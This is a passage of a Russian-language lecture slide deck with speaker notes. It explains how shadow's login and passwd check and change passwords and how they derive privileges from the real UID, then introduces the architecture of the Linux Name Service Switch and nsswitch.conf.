<div class="mt-1 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
Неудача фиксируется в системном журнале (<code>SYSLOG</code>) – попытки подбора
пароля оставляют след; к журналированию мы вернёмся в лекции об аудите.
</div>

<div class="text-xs opacity-70 mt-1">
shadow 4.17.4: <a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/login.c#L859">src/login.c#L859</a> ·
<a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/login.c#L902">#L902</a>.
</div>

<Refs ids="shadow-maint" />

<!--
Фрагмент начинается с повторения строк 859–862 (проверка «!»/«*» с предыдущего
слайда) – так видно, что ветвь else продолжается: дальше в ней обрабатывается пустое
поле пароля. Пустой хеш для pw_auth – немедленный успех без запроса пароля
(комментарий в pwauth.c честно замечает: пользователь всё равно мог бы просто нажать
Enter, так что введённая строка ни на что не влияет), поэтому login ограничивает
беспарольный вход заранее – параметром PREVENT_NO_AUTH из login.defs: yes – запрещён
всем, superuser (значение по умолчанию, подставляется при отсутствии параметра) –
запрещён только для root; запрет реализуется установкой failed = true, диалог при этом
продолжается. Далее переход от passwd к shadow, дословно повторяющий демо 11, но с
production-деталями. Если в поле пароля «x» (константа SHADOW_PASSWD_STRING) – читаем
теневую запись xgetspnam и далее работаем с sp_pwdp; login запущен с привилегиями
root, так что EACCES ему не грозит – ещё одна иллюстрация тезиса «проверка пароля
привилегированна». Отсутствие теневой записи при «x» в passwd – само по себе аномалия,
и она уходит в журнал. Сам акт проверки инкапсулирован в pw_auth: нулевой результат –
успех; ненулевой – запись в syslog о неверном пароле (след для аудита и
fail2ban-подобных средств) и установка общего флага failed.
-->

---

# `login`: функция `pw_auth`

<div class="grid grid-cols-[1.12fr_1fr] gap-4 mt-1 items-start">
<div>

<CodeSnippet src="snippets/pwauth-pw_auth.c" title="lib/pwauth.c" tag="shadow 4.17.4" fontSize="0.48rem">
  <TCallout :line="2" :col="1" :span="45" :n="1" />
  <TCallout :line="10" :col="9" :span="25" :n="2" />
  <TCallout :line="13" :col="9" :span="39" :n="3" />
  <TCallout :line="15" :col="17" :span="36" :n="4" />
  <TCallout :line="20" :col="9" :span="18" :n="5" />
</CodeSnippet>

</div>
<div>

<CodeSnippet src="snippets/encrypt-pw_encrypt.c" title="lib/encrypt.c" tag="shadow 4.17.4" fontSize="0.48rem">
  <TCallout :line="6" :col="9" :span="25" :n="6" />
</CodeSnippet>

<div class="mt-2 text-xs space-y-1">
<div><span class="co-ball">1</span> функция принимает на вход хеш (<code>cipher</code>) и имя пользователя</div>
<div><span class="co-ball">2</span> запрашивается ввод пароля (<code>agetpass</code> –
безопасная версия <Man p="getpass(3)" />)</div>
<div><span class="co-ball">3</span> введённый пароль хешируется…</div>
<div><span class="co-ball">6</span> …с помощью той же функции <Man p="crypt(3)" /></div>
<div><span class="co-ball">4</span> аутентификация – хеши сравниваются с помощью <code>strcmp</code></div>
<div><span class="co-ball">5</span> открытый пароль стирается из памяти</div>
</div>

</div>
</div>

<v-click>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
<b>Вывод:</b> реализуемый системной утилитой <code>login</code> алгоритм аналогичен демо 11: 
<code>getpwnam → getspnam → getpass → crypt → strcmp</code>.
В Ubuntu 26.04 штатный <code>/usr/bin/login</code> (пакет <b>util-linux</b>) и сборка из пакета <b>shadow</b>
с PAM делегируют этот шаг модулям подсистемы PAM.
</div>

</v-click>

<div class="text-xs opacity-70 mt-1">
shadow 4.17.4: <a href="https://github.com/shadow-maint/shadow/blob/4.17.4/lib/pwauth.c#L115">lib/pwauth.c#L115</a> ·
<a href="https://github.com/shadow-maint/shadow/blob/4.17.4/lib/encrypt.c#L26">lib/encrypt.c#L26</a>.
</div>

<Refs ids="shadow-maint man-crypt3 util-linux-login" />

<!--
Финальный фрагмент – сердце проверки, функция pw_auth из библиотеки shadow (комментарий
в её заголовке так и гласит: perform getpass/crypt authentication). Пустой хеш – вход
без пароля (поведение связки с nullok мы видели в демо 06); agetpass – внутренняя
безопасная версия getpass (выделяет защищённый буфер, контролирует длину);
pw_encrypt – тонкая обёртка crypt (справа), добавляющая диагностику неподдерживаемых
алгоритмов; strcmp решает исход; erase_pass гарантированно стирает открытый пароль.
Алгоритм тот же, что в нашем демо, – различия только в аккуратности обращения с
памятью и диагностике. Замыкание на современность: в Ubuntu 26.04 /usr/bin/login
собран из util-linux и аутентифицирует через pam_authenticate, и сборка shadow с
USE_PAM делает то же – классический путь, который мы разобрали, стал содержимым
модуля pam_unix. Что такое PAM и как устроены его модули – тема лекции 3.
-->

---

# `passwd`: полномочия задаёт реальный UID

<div>

setuid-утилита `passwd` (пакет **shadow** – из него собран `/usr/bin/passwd` в
Ubuntu 26.04) используется для управления паролем. Так как эти
операции подразумевают редактирование `/etc/shadow`,
euid процесса должен быть 0, реальные же проверки доступа (кто запустил, 
разрешена ли операция) выполняются на основе UID пользователя – **ruid** процесса.

</div>

<div class="grid grid-cols-[1.12fr_1fr] gap-4 mt-2 items-start">
<div>

<CodeSnippet src="snippets/passwd-target.c" title="src/passwd.c · main" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="1" :col="9" :span="26" :n="1" />
  <TCallout :line="3" :col="9" :span="21" :n="2" />
  <TCallout :line="5" :col="9" :span="29" :n="3" />
  <TCallout :line="11" :col="9" :span="44" :n="3" />
</CodeSnippet>

<div class="mt-2 text-xs space-y-1">
<div><span class="co-ball">1</span> флаг <code>amroot</code> выставляется только если <b>реальный</b> UID = 0 – 
утилиту запустил root (euid из-за setuid-бита всегда 0)</div>
<div><span class="co-ball">2</span> функция <code>get_my_pwent</code> используется для 
чтения записи <code>struct passwd</code> <b>реального пользователя</b></div>
<div><span class="co-ball">3</span> запись цели читается по имени; не-root работает <b>только со своей</b>:
<code>pw_uid</code> цели сравнивается с реальным UID</div>
</div>

</div>
<div>

<CodeSnippet src="snippets/myname-get_my_pwent.c" title="lib/myname.c" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="4" :col="9" :rows="2" :span="29" :n="4" />
  <TCallout :line="10" :col="25" :span="10" :n="4" />
  <TCallout :line="13" :col="9" :span="24" :n="5" />
</CodeSnippet>

<div class="mt-2 text-xs space-y-1">
<div><span class="co-ball">4</span> полученное от <code>getlogin()</code> имя пользователя
используется, только если его запись совпала с ruid</div>
<div><span class="co-ball">5</span> иначе – напрямую с помощью <code>getpwuid(getuid())</code></div>
</div>

</div>
</div>

<div class="text-xs opacity-70 mt-2">
shadow 4.17.4: <a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/passwd.c#L904">src/passwd.c#L904</a> ·
<a href="https://github.com/shadow-maint/shadow/blob/4.17.4/lib/myname.c#L25">lib/myname.c#L25</a>.
</div>

<Refs ids="shadow-maint man-passwd1" />

<!--
Второй пример построен на другой стороне той же механики. Показанный код полномочий –
общая часть обеих сборок passwd (с PAM и без неё), то есть он выполняется и в штатном
passwd Ubuntu 26.04. login запускается от root и
понижает привилегии; passwd – наоборот, запускается обычным пользователем, а привилегии
получает через setuid-бит (демо 03). Отсюда главный вопрос утилиты – не «есть ли у меня
права» (есть: euid = 0), а «кто меня запустил и на что он уполномочен». Ответ даёт
реальный UID, который setuid-бит не меняет (раздел 2.4): amroot – это getuid() == 0,
а не geteuid(); собственная запись ищется get_my_pwent – getlogin() с контрольной
сверкой pw_uid == ruid (одно имя может делить UID), иначе прямое getpwuid(getuid()).
Имя целевой записи (name) при этом берётся из аргумента командной строки, а при его
отсутствии – из собственной записи (этот фрагмент опущен на слайде). Финальная
проверка полномочий симметрична: если цель – чужая запись (pw_uid != getuid())
и вызвавший не root, утилита завершается. Это образцовая дисциплина для любой
setuid-программы: полномочия выводятся из ruid, а euid используется лишь как ключ к
файлам.
-->

---

# `passwd -S` и `-l`: статус пароля и блокировка

<div class="grid grid-cols-[1.08fr_1fr] gap-4 mt-1 items-start">
<div>

<CodeSnippet src="snippets/passwd-pw_status.c" title="src/passwd.c · pw_status" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="3" :col="9" :span="35" :n="3" />
</CodeSnippet>

<CodeSnippet src="snippets/passwd-print_status.c" title="src/passwd.c · print_status" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="6" :col="9" :span="35" :n="1" />
  <TCallout :line="11" :col="32" :span="23" :n="2" />
</CodeSnippet>

</div>
<div>

<CodeSnippet class="mt-2" src="snippets/passwd-lock.c" title="src/passwd.c · update_crypt_pw" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="3" :col="9" :span="25" :n="4" />
  <TCallout :line="6" :col="17" :span="29" :n="5" />
</CodeSnippet>

<div class="mt-2 text-xs space-y-1">
<div><span class="co-ball">1</span> команда просмотра статуса <code>-S</code>: выполняется чтение
<code>struct spwd</code> (раздел 5.2) и печать его полей (статус, дата смены,
<code>min</code>/<code>max</code>/<code>warn</code>/<code>inact</code>)</div>
<div><span class="co-ball">2</span> <span class="co-ball">3</span> маркер статуса
выводится из первого символа хеша: <br/><code>!</code>/<code>*</code> → <code>L</code>,
пустое поле → <code>NP</code>, иначе <code>P</code></div>
<div><span class="co-ball">4</span> <span class="co-ball">5</span> команда блокировки
<code>-l</code>: к строке спереди дописывается
<code>!</code>, и она перестаёт быть корректным хешем</div>
</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
Именно наличие символа <code>!</code> проверяет утилита <code>login</code> <br/>
(<code>'!' == user_passwd[0]</code>); разблокировка <code>-u</code> просто убирает первый символ.
</div>

</div>
</div>

<div class="text-xs opacity-70 mt-2">
shadow 4.17.4: <a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/passwd.c#L453">src/passwd.c#L453</a> ·
<a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/passwd.c#L439">#L439</a> ·
<a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/passwd.c#L534">#L534</a>.
</div>

<Refs ids="shadow-maint man-passwd1" />

<!--
Две «нечисловые» операции passwd, обе – прямая работа со строкой хеша. Первая: -S
(статус) – никакой магии, print_status читает теневую запись и печатает поля struct
spwd в одну строку; именно этот вывод мы разбирали в демо 06. Буква статуса – функция
pw_status от одного-единственного аргумента, строки хеша: первый символ '!' или '*'
значит L (заблокирован), пустая строка – NP (пароля нет), всё остальное – P. Вторая:
блокировка -l в update_crypt_pw – к хешу спереди дописывается '!' (xasprintf "!%s"),
после чего строка гарантированно не совпадёт ни с одним результатом crypt: сам хеш
сохранён, но недействителен. Разблокировка -u зеркальна – срезает первый символ (с
защитой: «!» без остатка снимать нельзя, получилась бы запись без пароля). Связать с
проверкой '!' в login и с демо 06 – студент видит один и тот же байт с трёх сторон:
утилита пишет, файл хранит, login проверяет.
-->

---

# `passwd`: смена пароля и новый хеш

<div class="grid grid-cols-[1.1fr_1fr] gap-4 mt-1">
<div>

<CodeSnippet src="snippets/passwd-old-verify.c" title="src/passwd.c · new_password" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="3" :col="9" :span="42" :n="1" />
  <TCallout :line="4" :col="17" :span="39" :n="2" />
  <TCallout :line="9" :col="17" :span="42" :n="2" />
  <TCallout :line="14" :col="25" :span="17" :n="3" />
</CodeSnippet>

</div>
<div class="flex flex-col justify-between">

<CodeSnippet src="snippets/passwd-new-hash.c" title="src/passwd.c · new_password" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="4" :col="9" :rows="2" :span="36" :n="4" />
</CodeSnippet>

<CodeSnippet src="snippets/passwd-update_shadow.c" title="src/passwd.c · update_shadow" tag="shadow 4.17.4" fontSize="0.5rem">
  <TCallout :line="3" :col="9" :span="46" :n="5" />
  <TCallout :line="6" :col="25" :span="34" :n="6" />
</CodeSnippet>

</div>
</div>

<div class="grid grid-cols-[1.1fr_1fr] gap-4 mt-1 text-xs">
<div class="space-y-1">
<div><span class="co-ball">1</span> старый пароль запрашивается только для <b>не-root</b></div>
<div><span class="co-ball">2</span> проверка старого
пароля – повторное хеширование по хранимому хешу</div>
<div><span class="co-ball">3</span> <code>sleep(1)</code> при неверном пароле –
торможение перебора</div>
</div>
<div class="space-y-1">
<div><span class="co-ball">4</span> хеширование нового пароля с заново 
сгенерированной солью</div>
<div><span class="co-ball">5</span> новый хеш записывается в поле
<code>sp_pwdp</code> копии теневой записи</div>
<div><span class="co-ball">6</span> дата смены
<code>sp_lstchg</code> – «сегодня» в днях от эпохи</div>
</div>
</div>

<div class="mt-2 p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs">
В сборке с PAM (пакет Ubuntu) эту фазу выполняет <code>pam_chauthtok</code> (лекция 3).
</div>

<div class="text-xs opacity-70 mt-1">
shadow 4.17.4: <a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/passwd.c#L197">src/passwd.c#L197</a> ·
<a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/passwd.c#L356">#L356</a> ·
<a href="https://github.com/shadow-maint/shadow/blob/4.17.4/src/passwd.c#L642">#L642</a>.
</div>

<Refs ids="shadow-maint man-passwd1 man-crypt3" />

<!--
Смена пароля в new_password – две фазы. Фаза проверки: не-root обязан подтвердить
знание старого пароля – agetpass, pw_encrypt по хранимому хешу (crypt_passwd загружен
из sp_pwdp ранее в main), сравнение строк; root фазу пропускает – его полномочия уже
установлены по ruid. Деталь обороны: при несовпадении – sleep(1), секунда задержки
обесценивает онлайн-перебор. Фаза записи: для нового пароля соль генерируется заново
(crypt_make_salt читает ENCRYPT_METHOD и параметры из login.defs – раздел 3.3), новый
хеш кладётся в crypt_passwd, затем update_shadow дублирует теневую запись (__spw_dup –
на слайде строка опущена), подменяет sp_pwdp (через тот же update_crypt_pw, что
обслуживает -l/-u/-d) и ставит sp_lstchg = сегодня (gettime()/DAY) – от этой отметки
отсчитывается вся политика устаревания chage. Поучительно, что смена пароля не
«обновляет» старый хеш, а строит независимый новый: прежняя соль нужна только для
проверки старого пароля. Важная оговорка про Ubuntu (заметка внизу слайда): его passwd
собран с USE_PAM, и интерактивную смену там выполняет pam_chauthtok (в итоге – модуль
pam_unix); new_password остаётся в ветви без PAM, а проверки полномочий и операции
-S/-l/-u общие для обеих сборок. Устно подытожить раздел: один API – три программы;
чтение = сравнение хешей, запись = новая соль + отметка времени, полномочия = реальный
UID.
-->

---
layout: section
---

# 6. Name Service Switch

<SectionTOC prefix="6" :current="1" :items="[
  'От локальных файлов к централизованной базе',
  'Архитектура NSS',
  'Конфигурация: nsswitch.conf',
  'SSSD и службы каталогов',
  'Производительность и кеширование',
  'Безопасность NSS',
]" />

<!--
Разделы 2–5 построили картину «одна машина – свои файлы»: учётные записи в /etc/passwd,
группы в /etc/group, и даже программный интерфейс (раздел 5) мы читали как обёртку над
этими файлами. Последний раздел лекции снимает это упрощение: в действительности вызовы
getpwnam и getaddrinfo идут через подсистему Name Service Switch, которая выбирает
источник данных по конфигурации – локальные файлы, DNS или централизованный каталог
предприятия. План: зачем понадобился такой диспетчер; его архитектура; конфигурация
nsswitch.conf с кодами состояния и действиями; связка с SSSD и каталогами LDAP/AD/IPA;
цена вопроса – производительность и кеши; и границы доверия – безопасность.
-->

---

# Проблема: локальные файлы – локальны

<div>

В рамках классического подхода Unix источником сведений об учётных записях и именах 
являются **локальные файлы**:

</div>

<div class="t-table text-xs mt-2">

| Файл | Содержимое |
|---|---|
| `/etc/passwd`, `/etc/group` | учётные записи, группы, членство (разделы 2.2–2.3) |
| `/etc/shadow` | хеши паролей и политика устаревания (раздел 3) |
| `/etc/hosts` | соответствие «имя узла → IP-адрес» |
| `/etc/services`, `/etc/protocols` | имена сетевых служб и протоколов |

</div>

<div class="mt-2">

<p style="margin-bottom: 0.35rem">Для отдельной машины схема работает. Однако в организации с сотнями узлов механизм файлов приводит к проблемам:</p>

- на каждой машине необходимо хранить копии файлов `/etc/passwd`, `/etc/shadow`, `/etc/group` и **поддерживать их согласованными**;
- каждого нового сотрудника приходится **вручную добавлять на всех машинах**;
- увольнение требует удаления записи **везде и сразу** – забытая копия продолжает давать доступ к системе;
- несмотря на все усилия, копии неизбежно **расходятся**: на одной машине имя `dave` получает UID 5000, на другой – 5001, и права на общих файловых ресурсах (NFS) указывают не на того субъекта.

</div>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<b>Требование к решению:</b> необходим <b>централизованный источник</b> сведений об учётных
записях (а также о политиках безопасности, названиях и адресах сервисов и проч.) – одна база 
на организацию, из которой машины получают информацию по сети.
</div>

<Refs ids="man-passwd man-group man-shadow glibc-manual-nss" />

<!--
Постановка проблемы. Всё, что мы изучили, предполагало локальные файлы – и для одной
машины это честная, простая схема. Но представим 500 серверов: завести пользователя –
значит разослать и согласовать три файла на 500 машинах. Главная техническая беда даже
не трудоёмкость, а рассинхронизация идентификаторов: UID – это то, что ядро пишет в
метки владения файлами (раздел 2.1), и если dave на двух машинах имеет разные UID, то
на общем NFS-томе его файлы принадлежат «кому-то другому». Обратная задача – оперативно
отключить уволенного – тоже требует атомарности, которой у ручного копирования нет.
Ответ индустрии – централизованные базы: сначала NIS от Sun, затем LDAP-каталоги.
Но остаётся вторая половина проблемы – следующий слайд.
-->

---

# Проблема: приложения привязаны к файлам

<div>

Централизованная база решает вопрос **хранения** и **управления**, но не вопрос **доступа**: тысячи давно написанных программ получают 
сведения с помощью стандартных вызовов libc, в том числе разобранных в разделе 5 – <Man p="getpwnam(3)" />, <Man p="getgrnam(3)" />, <Man p="getspent(3)" /> …

Добавление в libc функций получения информации из некоторой базы, аналогичных функциям чтения локальных файлов,
потребовало бы:

- **переписать** каждую программу под новый протокол – и повторять это при смене типа базы (NIS, LDAP, …);
- при необходимости усложнять реализацию, внедряя поддержку **нескольких протоколов** одновременно;
- **перекомпилировать и перевыпустить** всё: `login`, `sshd`, `ls`, `id`, собственное ПО организации;
- смириться с тем, что на время перехода старые исполняемые файлы продолжат читать локальные файлы – два механизма в одной системе.

<div class="p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs mt-3">
<b>Требование к решению:</b> источник данных должен меняться <b>конфигурацией, а не
кодом</b> – без переписывания и пересборки приложений.
</div>

<div class="p-2 border-l-4 border-teal-500 bg-teal-500/10 text-xs mt-3">
<b>Отчасти решение уже внедрено:</b> приложения не читают файлы напрямую, а вызывают
функции libc. Следовательно, выбирать и опрашивать источник можно <b>внутри библиотеки</b> –
интерфейс вызовов останется прежним.
</div>

</div>

<Refs ids="man-getpwnam man-getgrnam man-getaddrinfo glibc-manual-nss" />

<!--
Хранение – лишь половина задачи. Интерфейс доступа к учётным данным зафиксирован
десятилетиями: getpwnam, getgrnam, getaddrinfo и их родственники из раздела 5. Менять
этот контракт – значит трогать каждую программу: от системных утилит до прикладного ПО,
исходников которого может уже не быть. Это трудоёмко и рискованно: ошибка в переписанном
login стоит дорого. Ключевое наблюдение – приложения уже изолированы от файлов
библиотечным интерфейсом: getpwnam обещает вернуть struct passwd, но нигде не обещает,
что прочитает именно /etc/passwd. Значит, подмену источника можно выполнить в одном
месте – внутри libc, сохранив интерфейс. Именно это и делает NSS.
-->

---

# NSS: конфигурируемые источники данных

<div>

**Name Service Switch (NSS)** – конфигурируемая подсистема библиотеки C, которая перенаправляет запросы стандартных функций (<Man p="getpwnam(3)" />, <Man p="getgrnam(3)" />, <Man p="getspent(3)" />, …) **источникам данных**: локальным файлам, DNS, сетевым каталогам.

</div>

<Timeline height="10.5em" class="mt-3" :items="[
  { year: '1985', head: 'NIS (Sun)', text: 'первая массовая сетевая база учётных записей («Yellow Pages»)' },
  { year: '1992', head: 'Solaris 2', text: 'nsswitch.conf: единая точка выбора источника для всех баз', hot: true },
  { year: '1997', head: 'glibc 2.0', text: 'схема Solaris перенесена в GNU libc – NSS приходит в Linux' },
  { year: '2009', head: 'SSSD', text: 'демон-посредник к LDAP, Active Directory, FreeIPA' },
]" />

<div class="grid grid-cols-2 gap-3 mt-2 text-xs">
<div class="p-2 border-l-4 border-teal-500 bg-teal-500/10">
<b>Идея:</b> вызов <code>getpwnam("dave")</code> не обязан читать
<code>/etc/passwd</code> – диспетчер в glibc перебирает перечисленные в конфигурации
источники, и ответ может прийти из централизованной базы организации.
</div>
<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10">
<b>Обратная совместимость:</b> локальные файлы остаются одним из источников,
интерфейс функций не меняется – существующие программы работают без пересборки,
ничего «не зная» о других источниках информации.
</div>
</div>

<div class="mt-2 p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs">
<b>Обратите внимание:</b> NSS – механизм конкретной реализации libc, а не часть POSIX: в Linux его
предоставляет glibc. Другие реализации – musl (Alpine), bionic (Android) – NSS
не поддерживают: состав источников и порядок их опроса там жёстко задан самой библиотекой.
</div>

<Refs ids="glibc-manual-nss man-nsswitch sssd-docs" />

<!--
Решение пришло из Solaris. Sun, автор NIS, столкнулась с зоопарком источников раньше
всех – и в Solaris 2 (1992) ввела nsswitch.conf: одна строка конфигурации на каждую
базу данных, перечисляющая источники по порядку. Схему перенял Ульрих Дреппер с
коллегами в GNU libc 2.0 (1997) – с тех пор NSS есть в каждом дистрибутиве Linux
(руководство glibc прямо называет Solaris 2 образцом). До NSS порядок поиска имён в
Linux задавался ad-hoc файлами вроде /etc/host.conf и перекомпиляцией libc с поддержкой
NIS. Обе цели из постановки задачи достигнуты: источник задаётся конфигурацией, а не
кодом; старые программы работают как раньше, потому что files – лишь один из источников,
а интерфейс getpwnam неизменен. SSSD (2009, проект Red Hat/FreeIPA) – современное
звено той же цепочки: модуль NSS + демон с кешем, скрывающий детали LDAP/AD/IPA
(раздел 6.4). Оговорка про памятку: NSS – не стандарт POSIX, а соглашение конкретной
libc; musl (основа Alpine) и bionic (Android) nsswitch.conf игнорируют – там порядок
источников зашит в код библиотеки, и, например, libnss_sss там просто не подключить.
-->

---
layout: section
---

# 6. Name Service Switch

<SectionTOC prefix="6" :current="2" :items="[
  'От локальных файлов к централизованной базе',
  'Архитектура NSS',
  'Конфигурация: nsswitch.conf',
  'SSSD и службы каталогов',
  'Производительность и кеширование',
  'Безопасность NSS',
]" />

---

# Три уровня абстракции: приложение, диспетчер glibc, модули-источники

<div class="nss-arch mt-9">
  <div class="na-row">
    <div class="bf-block bf-fill-tint na-wide">
      <div class="bf-head">Приложения</div>
      <div class="bf-sub"><code>login</code> · <code>sshd</code> · <code>id</code> · ваша программа – вызовы getpwnam(3), getgrnam(3), …</div>
    </div>
  </div>
  <div class="na-link"><div class="na-arrow"></div><div class="na-label">вызов функции libc</div></div>
  <div class="na-row">
    <div class="bf-block bf-fill-dark na-wide">
      <div class="bf-head">Диспетчер NSS в glibc</div>
      <div class="bf-sub">читает /etc/nsswitch.conf: какие источники и в каком порядке опрашивать</div>
    </div>
  </div>
  <div class="na-link"><div class="na-arrow"></div><div class="na-label">вызов функции модуля: _nss_&lt;источник&gt;_&lt;функция&gt;()</div></div>
  <div class="na-row na-mods">
    <div class="bf-block bf-fill-accent"><div class="bf-head bf-mono">files</div><div class="bf-sub">/etc/passwd · /etc/hosts и другие файлы</div></div>
    <div class="bf-block bf-fill-tint"><div class="bf-head bf-mono">dns</div><div class="bf-sub">резолвер DNS (resolv.conf)</div></div>
    <div class="bf-block bf-fill-tint"><div class="bf-head bf-mono">sss</div><div class="bf-sub">демон SSSD → LDAP, AD, FreeIPA</div></div>
    <div class="bf-block bf-fill-tint"><div class="bf-head bf-mono">winbind</div><div class="bf-sub">Samba: домены Windows</div></div>
    <div class="bf-block bf-fill-tint"><div class="bf-head bf-mono">…</div><div class="bf-sub">resolve, compat, myhostname</div></div>
  </div>
</div>

<div class="mt-8 p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs">
Подсистема работает <b>в пользовательском пространстве</b>: диспетчер – код glibc внутри
процесса приложения, модули – разделяемые библиотеки. Ядро в выборе источника не участвует.
</div>

<Refs ids="glibc-manual-nss man-nsswitch" />

<style>
.nss-arch { display: flex; flex-direction: column; font-size: 0.78rem; text-align: center; }
.nss-arch .na-row { display: flex; gap: 0.6em; justify-content: center; }
.nss-arch .na-wide { flex: 0 1 34em; }
.nss-arch .na-mods .bf-block { flex: 1 1 0; }
.nss-arch .na-link { display: flex; align-items: center; justify-content: center; gap: 0.7em; height: 2.3em; }
.nss-arch .na-arrow { width: 2px; height: 2em; background: #555; position: relative; }
.nss-arch .na-arrow::after { content: ''; position: absolute; bottom: -4px; left: -3px; border: 4px solid transparent; border-top-color: #555; }
.nss-arch .na-label { font-size: 0.68rem; color: #555; font-style: italic; }
</style>

<!--
Архитектура в один кадр: три уровня. Верхний – обычные приложения с теми же вызовами
libc, что мы разбирали в разделе 5; они не меняются. Средний – диспетчер NSS внутри
glibc: по имени базы данных (passwd, hosts, …) он находит в /etc/nsswitch.conf список
источников и опрашивает их по порядку. Нижний – модули-источники: files читает
классические файлы, dns ходит к серверам DNS, sss – к демону SSSD, за которым каталог
организации, winbind – к Samba. Важная оговорка: всё это – пользовательское
пространство, код внутри самого процесса; ядро предоставляет лишь обычные системные
вызовы (открыть файл, отправить пакет). Поэтому NSS – механизм КАЖДОГО процесса:
и у ls, и у sshd с euid 0 – свои копии той же логики. К последствиям для безопасности
вернёмся в разделе 6.6.
-->

---

# Модуль NSS – динамическая библиотека с определённым названием

<div class="grid grid-cols-[1fr_1.1fr] gap-4 items-start">
<div>

Соглашение связывает **название источника** в конфигурации с библиотекой и её функциями:

- источник `sss` → библиотека `libnss_sss.so.2`;
- поиск в базе `passwd` по имени → функция `_nss_sss_getpwnam_r()`;
- glibc загружает модуль динамически (<Man p="dlopen(3)" />) при первом обращении.

Модули устанавливаются в систему:

- `files`, `dns`, `compat` – в составе `libc6`;
- `systemd`, `sss`, `resolve`, `winbind` – пакетами `libnss-*` (`libnss-systemd` – по умолчанию).

</div>
<div>

<TerminalCapture src="captures/12-nss-hosts.txt" section="Модули NSS" title="Ubuntu Server 26.04 · модули NSS" fontSize="0.47rem">
  <TCallout :line="8" :col="1" :span="15" :n="1" />
  <TCallout :line="12" :col="1" :span="16" :n="2" />
  <TCallout :line="16" :col="63" :span="19" :n="3" />
</TerminalCapture>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<div class="space-y-1">
<div><span class="co-ball">1</span> источнику <code>sss</code> соответствует <code>libnss_sss.so.2</code></div>
<div><span class="co-ball">2</span> модуль установлен пакетом <code>libnss-sss</code></div>
<div><span class="co-ball">3</span> экспортируемая функция поиска в базе <code>passwd</code></div>
</div>
</div>

<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs mt-2">
Начиная с glibc 2.34 модули <code>files</code> и <code>dns</code> слинкованы
<b>в саму libc</b> (быстрее и работает со статической сборкой);
<code>libnss_files.so.2</code> и <code>libnss_dns.so.2</code> сохранены
для совместимости.
</div>

</div>
</div>

<Refs ids="glibc-manual-nss man-nsswitch sssd-docs" />

<!--
Механика уровня модулей. Всё держится на соглашении об именах: встретив в конфигурации
источник sss, glibc берёт libnss_sss.so.2 и ищет в ней _nss_sss_getpwnam_r – имя
склеивается из источника и запрошенной операции (суффикс _r – реентерабельный вариант,
раздел 5.1). В транскрипте: модули стандартного пути Ubuntu Server 26.04
(/usr/lib/x86_64-linux-gnu; имена без .2 – ссылки для компоновки); dpkg -S показывает, что sss принесён пакетом libnss-sss;
objdump -T подтверждает экспорт функций поиска. Расширяемость очевидна: новый источник –
это просто новая библиотека с правильными именами, ни glibc, ни приложения менять не
нужно. Оговорка про glibc 2.34: files и dns теперь живут внутри libc (ускорение и
поддержка статической линковки), но файлы-заглушки оставлены – и соглашение для
сторонних модулей неизменно. Какие источники опрашивать – решает /etc/nsswitch.conf,
к нему и переходим.
-->

---
layout: section
---

# 6. Name Service Switch

<SectionTOC prefix="6" :current="3" :items="[
  'От локальных файлов к централизованной базе',
  'Архитектура NSS',
  'Конфигурация: nsswitch.conf',
  'SSSD и службы каталогов',
  'Производительность и кеширование',
  'Безопасность NSS',
]" />

---

# `/etc/nsswitch.conf`: каждой базе – свой список источников

<div class="grid grid-cols-[1fr_1.05fr] gap-4 items-start">
<div>

Конфигурационный файл `/etc/nsswitch.conf` задаёт список источников для 
различных **баз данных**. Формат – одна строка на базу:

<div class="py-2 px-1 bg-gray-100 rounded text-sm font-mono mt-1">
база: источник [действие] источник …
</div>

- источники опрашиваются **слева направо**, пока один из них не даст ответ (точные правила обхода – далее);
- необязательные **действия** в квадратных скобках меняют порядок обхода;
- правила действуют глобально в пределах системы – строка действует на **все** программы: и на `ls`, и на `sshd`, и на `getent`.

<div class="p-2 border-l-4 border-sky-500 bg-sky-500/10 text-xs mt-2">
Начиная с glibc 2.33 изменения файла подхватываются работающими процессами
<b>автоматически</b>; ранее конфигурация читалась один раз на процесс.
</div>

</div>
<div>

<TerminalCapture src="captures/12-nss-hosts.txt" section="Конфигурация по умолчанию" title="Ubuntu Server 26.04 · умолчания" fontSize="0.5rem">
  <TCallout :line="3" :col="1" :span="6" :n="1" />
  <TCallout :line="3" :col="17" :span="13" :n="2" />
  <TCallout :line="8" :col="17" :span="9" :n="3" />
</TerminalCapture>

<div class="mt-2 p-2 border-l-4 border-amber-500 bg-amber-500/10 text-xs">
<div class="space-y-1">
<div><span class="co-ball">1</span> база данных (<code>passwd</code> – учётные записи)</div>
<div><span class="co-ball">2</span> источники: локальные файлы, затем <code>systemd</code> (учётные записи, которые ведёт systemd)</div>
<div><span class="co-ball">3</span> названия сетевых узлов: сначала из <code>/etc/hosts</code>, затем DNS</div>
</div>
</div>

</div>
</div>

<Refs ids="man-nsswitch glibc-manual-nss" />

<!--
Центральная конфигурация. Синтаксис минимален: имя базы, двоеточие, упорядоченный
